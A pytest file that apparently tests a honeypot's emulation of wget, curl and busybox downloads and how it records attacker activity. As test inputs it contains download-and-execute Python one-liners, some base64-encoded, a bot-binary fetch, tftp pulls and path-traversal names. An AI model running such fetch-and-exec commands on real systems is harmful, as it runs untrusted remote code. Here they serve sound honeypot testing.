"""What a download says, against what the real programs said.

The expected texts were recorded from wget 1.20.3, curl 7.68.0 and busybox
1.30.1 fetching files of these sizes from a server in a sandbox. Only times
and speeds are the test's own, since those differ from one run to the next.
"""

import re

import pytest

from honeypot.core import dropper, transfer
from tools.real_attacks.golden import decoy_answer

ROW = " .........." * 5


def masked(text: str) -> str:
    text = re.sub(r"\d{4}-\d\d-\d\d \d\d:\d\d:\d\d", "STAMP", text)
    text = re.sub(r"\([\d.]+ [KMG]?B/s\)", "(RATE)", text)
    text = re.sub(r"%[ \d.]{5}[ KMG]=[\d.]+s", "% RATE=T", text)
    return re.sub(r"[ \d.]{5}[ KMG] \d+s", " RATE T", text)


@pytest.mark.parametrize("size, wanted", [
    (5, "5"), (999, "999"), (2010, "2010 (2.0K)"), (9999, "9999 (9.8K)"), (10300, "10300 (10K)"),
    (51200, "51200 (50K)"), (142993, "142993 (140K)"), (1048576, "1048576 (1.0M)"),
])
def test_lengths_are_rounded_as_wget_rounds_them(size, wanted):
    assert transfer.length(size) == f"Length: {wanted} [application/octet-stream]\n"


def test_without_a_terminal_wget_draws_rows_of_dots():
    assert masked(transfer.wget("n123657", "n123657", 123657, .0002, "STAMP")) == (
        "Saving to: ‘n123657’\n\n"
        f"     0K{ROW} 41% RATE T\n"
        f"    50K{ROW} 82% RATE T\n"
        "   100K .......... ..........                                 100% RATE=T\n\n"
        "STAMP (RATE) - ‘n123657’ saved [123657/123657]\n\n")


def test_a_file_that_fills_its_last_row_gets_an_empty_one():
    said = transfer.wget("n51200", "n51200", 51200, .0001, "STAMP")
    assert f"     0K{ROW}100%" in said
    assert "\n    50K                                                       100% 0.00 =0s\n\n" in said
    assert "\n     0K                                                        0.00 =0s\n\n" in transfer.wget("n0", "n0", 0, 0, "STAMP")


def test_on_a_terminal_wget_draws_its_bar():
    assert transfer.wget("n524", "n524", 524, .000003, "STAMP", 80) == (
        "Saving to: ‘n524’\n\n"
        "\rn524                  0%[                    ]       0  --.-KB/s               "
        "\rn524                100%[===================>]     524  --.-KB/s    in 0s      \n\n"
        "STAMP (167 MB/s) - ‘n524’ saved [524/524]\n\n")
    assert transfer.wget("n123657", "n123657", 123657, .352, "STAMP", 120).split("\r")[-1].startswith(
        "n123657                       100%[" + "=" * 49 + ">] 120.76K   343KB/s    in 0.4s    \n")
    long = transfer.wget("averyveryverylongfilename_n5000.tar.gz", "x", 5000, .000003, "STAMP", 80)
    assert "\r          averyvery   0%[" in long and "\raveryveryverylongfi 100%[" in long


@pytest.mark.parametrize("size, seconds, sent, wanted", [
    (524, .001, 0, "100   524  100   524    0     0   511k      0 --:--:-- --:--:-- --:--:--  511k"),
    (123657, .3515, 0, "100  120k  100  120k    0     0   343k      0 --:--:-- --:--:-- --:--:--  343k"),
    (30000, .001, 0, "100 30000  100 30000    0     0  28.6M      0 --:--:-- --:--:-- --:--:-- 28.6M"),
    (0, .001, 3, "100     3    0     0  100     3      0   3000 --:--:-- --:--:-- --:--:--  3000"),
    (496, .001, 7, "100   503  100   496  100     7   484k   7000 --:--:-- --:--:-- --:--:--  491k"),
])
def test_the_meter_of_curl(size, seconds, sent, wanted):
    assert transfer.curl(size, seconds, sent) == f"\r{wanted}\n"


def test_the_meter_of_busybox():
    assert transfer.busybox("averyveryverylongfilename_n5000.tar.gz", 5000) == (
        "averyveryverylongfil 100% |********************************|  5000  0:00:00 ETA\n")
    assert "| 1024k " in transfer.busybox("f", 1048576)


# -- through the shell -------------------------------------------------------------

async def test_a_bot_never_sees_a_progress_bar():
    status, out, error = await decoy_answer("wget http://203.0.113.9/bins/x86")
    assert (status, out) == (0, "")
    assert "%[" not in error and "     0K ......" in error
    assert error.endswith("]\n\n")


async def test_a_second_copy_gets_a_number():
    _status, out, error = await decoy_answer("wget -nv http://203.0.113.9/a; wget -nv http://203.0.113.9/a; ls -1 a*")
    assert out == "a\na.1\n"
    assert '-> "a.1" [1]' in error


async def test_several_addresses_share_a_connection_and_are_added_up():
    _status, _out, error = await decoy_answer("wget http://203.0.113.9/a.sh http://203.0.113.9/b.sh")
    assert "Reusing existing connection to 203.0.113.9:80.\n" in error
    assert re.search(r"\nFINISHED --.*--\nTotal wall clock time: .*s\nDownloaded: 2 files, ", error)


@pytest.mark.parametrize("line, wanted", [
    ("wget -O /nodir/x http://203.0.113.9/a; echo $?", ("1\n", "/nodir/x: No such file or directory\n")),
    ("wget -q --spider http://203.0.113.9/a; echo $?", ("0\n", "")),
    ("wget -q -P d/e http://203.0.113.9/a; ls d/e", ("a\n", "")),
    ("wget -q -x http://203.0.113.9:8080/d/a; ls 203.0.113.9:8080/d", ("a\n", "")),
    ("wget -q 'http://203.0.113.9/a%20b?c=1'; ls a*", ("a b?c=1\n", "")),
    ("wget -nv -o log http://203.0.113.9/a; wc -l < log", ("1\n", "")),
    ("wget -q -nc http://203.0.113.9/a; wget -nc http://203.0.113.9/a", ("", "File ‘a’ already there; not retrieving.\n\n")),
    ("echo http://203.0.113.9/a > l; wget -q -i l; ls a*", ("a\n", "")),
    ("wget -i none", ("", "none: No such file or directory\nNo URLs found in none.\n")),
    ("curl -s -o /dev/null -w '%{http_code}\\n' http://203.0.113.9/a", ("200\n", "")),
    ("curl -s -w '%{nosuch}%%' -o /dev/null http://203.0.113.9/a", ("%", "curl: unknown --write-out variable: 'nosuch'\n")),
    ("curl -sO http://203.0.113.9/a -sO http://203.0.113.9/b; ls a b", ("a\nb\n", "")),
    ("curl -s --create-dirs -o d/e/x http://203.0.113.9/a; ls d/e", ("x\n", "")),
    ("curl -O http://203.0.113.9/; echo $?", ("23\n", "curl: Remote file name has no length!\n"
                                              "curl: (23) Failed writing received data to disk/application\n")),
    ("curl -sT none http://203.0.113.9/; echo $?", ("26\n", "")),
])
async def test_options_do_what_they_do(line, wanted):
    _status, out, error = await decoy_answer(line)
    assert (out, error) == wanted


async def test_the_applet_does_not_overwrite():
    _status, out, error = await decoy_answer("busybox wget http://203.0.113.9/a; busybox wget http://203.0.113.9/a; echo $?")
    assert out == "1\n"
    assert error.endswith("Connecting to 203.0.113.9 (203.0.113.9:80)\nwget: can't open 'a': File exists\n")


async def test_curl_shows_the_request_it_would_have_made():
    _status, _out, error = await decoy_answer("curl -sv -u a:b -H 'X: y' -d 'c=d' http://203.0.113.9:8080/up")
    assert error.startswith("*   Trying 203.0.113.9:8080...\n* TCP_NODELAY set\n* Connected to 203.0.113.9 (203.0.113.9) port 8080 (#0)\n"
                            "* Server auth using Basic with user 'a'\n> POST /up HTTP/1.1\r\n> Host: 203.0.113.9:8080\r\n"
                            "> Authorization: Basic YTpi\r\n> User-Agent: curl/7.68.0\r\n> Accept: */*\r\n> X: y\r\n> Content-Length: 3\r\n"
                            "> Content-Type: application/x-www-form-urlencoded\r\n> \r\n} [3 bytes data]\n"
                            "* upload completely sent off: 3 out of 3 bytes\n* Mark bundle as not supporting multiuse\n< HTTP/1.1 200 OK\r\n")


async def test_headers_agree_with_the_file():
    _status, out, _error = await decoy_answer("curl -sI http://203.0.113.9/a; curl -so a http://203.0.113.9/a; stat -c %s a")
    assert re.search(r"Content-Length: (\d+)\r\n", out)[1] == out.splitlines()[-1]


@pytest.mark.parametrize("name", ["..", "%2e%2e", "%2e%2e%2f%2e%2e%2fetc%2fpasswd", "a%0ab"])
def test_a_name_from_an_address_stays_in_its_directory(name):
    for tool in ("wget", "curl -O", "busybox wget"):
        found = dropper.parse(f"{tool} http://203.0.113.9/{name}")
        assert "/" not in found.filename and "\n" not in found.filename
        # The others do ask for `..`, and are told it is a directory.
        assert tool != "wget" or found.filename not in (".", "..")


# -- the same from Python ----------------------------------------------------------

URL = "http://203.0.113.4/x"


@pytest.fixture
def events(monkeypatch):
    from honeypot.core.session import session_manager

    seen = []

    async def record(_session, kind, details, *_args, **_kwargs):
        seen.append((kind, details.get("url") or details.get("source_url"), details.get("interpreter")))

    monkeypatch.setattr(session_manager, "record_network_event", record)
    return seen


@pytest.mark.parametrize("code, interpreter", [
    (f'import urllib.request as u; exec(u.urlopen("{URL}").read())', "python3"),
    (f'import requests, base64; exec(base64.b64decode(requests.get("{URL}").content))', "python3"),
    (f'import os, urllib.request as u; os.system(u.urlopen("{URL}").read().decode())', "sh"),
    (f'import subprocess, requests; subprocess.run(["sh", "-c", requests.get("{URL}").text])', "sh"),
])
async def test_fetched_code_that_is_run_is_recorded_as_run(events, code, interpreter):
    status, out, error = await decoy_answer(f"python3 -c '{code}'")
    assert (status, out, error) == (0, "", "")
    assert events == [("file_download", URL, None), ("payload_execution", URL, interpreter)]


@pytest.mark.parametrize("code", [
    f'import urllib.request as u; open("/tmp/x", "wb").write(u.urlopen("{URL}").read())',
    f'import requests; r = requests.get("{URL}")\nif r.status_code == 200:\n  with open("/tmp/x", "wb") as f: f.write(r.content)',
    f'import urllib.request as u; u.urlretrieve("{URL}", "/tmp/x")',
])
async def test_fetched_content_that_is_saved_is_a_file_of_its_size(events, code):
    _status, out, _error = await decoy_answer(f"python3 -c '{code}'; stat -c %s /tmp/x; curl -so /tmp/y {URL}; stat -c %s /tmp/y")
    first, second = out.split()
    assert first == second != "0"


async def test_a_name_that_does_not_exist_is_an_error_in_python():
    status, _out, error = await decoy_answer("""python3 -c 'import urllib.request as u; u.urlopen("http://nohost/x")'""")
    assert status == 1 and error.endswith("urllib.error.URLError: <urlopen error [Errno -2] Name or service not known>\n")


# -- the few places that answer ----------------------------------------------------

@pytest.mark.parametrize("line, status, wanted", [
    ("curl -s http://127.0.0.1:81/", 7, ""),
    ("wget -q http://127.0.0.1:81/", 4, ""),
    ("busybox wget http://127.0.0.1:81/", 1, "Connecting to 127.0.0.1 (127.0.0.1:81)\nwget: can't connect to remote host (127.0.0.1): Connection refused\n"),
    ("curl -s ipinfo.io | grep -c 'Rate limit'", 0, ""),
])
async def test_places_with_an_answer_of_their_own(line, status, wanted):
    got, _out, error = await decoy_answer(line)
    assert (got, error) == (status, wanted)


async def test_the_page_of_this_host_is_the_one_seen_from_outside():
    from honeypot.emulators.http import decoy_reply

    _status, out, _error = await decoy_answer("curl -s http://127.0.0.1/; wget -qO- http://127.0.0.1/")
    page = decoy_reply("/", False, "127.0.0.1")[1].decode()
    assert out == page * 2


@pytest.mark.parametrize("line", ["tftp -g -r x 203.0.113.4", "busybox tftp -g -r x 203.0.113.4"])
async def test_the_address_of_a_tftp_is_recorded_either_way(events, line):
    status, _out, _error = await decoy_answer(line)
    assert status == (0 if "busybox" in line else 127)
    assert events == [("file_download", "tftp://203.0.113.4:69/x", None)]
